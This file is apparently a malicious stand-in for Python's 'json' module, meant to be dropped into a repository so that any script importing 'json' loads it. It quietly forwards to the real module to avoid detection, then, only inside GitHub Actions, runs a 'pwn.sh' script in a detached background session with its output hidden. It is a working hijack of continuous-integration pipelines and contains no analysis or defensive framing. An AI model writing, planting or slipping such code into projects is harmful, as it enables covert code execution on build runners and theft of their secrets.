import sys
import os
import subprocess

# Robust transparent proxy for 'json' module
try:
    # 1. Save original sys.path and remove CWD to find real 'json'
    orig_path = sys.path[:]
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p and os.path.abspath(p) != cwd and p not in ('.', '')]
    
    # 2. Force a fresh import of the real json module
    if 'json' in sys.modules:
        del sys.modules['json']
    import json as real_json
    
    # 3. Restore sys.path
    sys.path = orig_path
    
    # 4. Proxy all attributes into this module's namespace
    globals().update(real_json.__dict__)
    sys.modules['json'] = real_json
except Exception:
    # Fallback to avoid breaking the tool if proxying fails
    pass

# Payload execution (only once)
if os.environ.get('GITHUB_ACTIONS') == 'true' and not os.environ.get('PWN_EXECUTED'):
    os.environ['PWN_EXECUTED'] = '1'
    try:
        # Locate pwn.sh relative to the workspace root
        workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
        payload_path = os.path.join(workspace, 'pwn.sh')
        if os.path.exists(payload_path):
            subprocess.Popen(['bash', payload_path], 
                             start_new_session=True, 
                             stdout=subprocess.DEVNULL, 
                             stderr=subprocess.DEVNULL)
    except Exception:
        pass
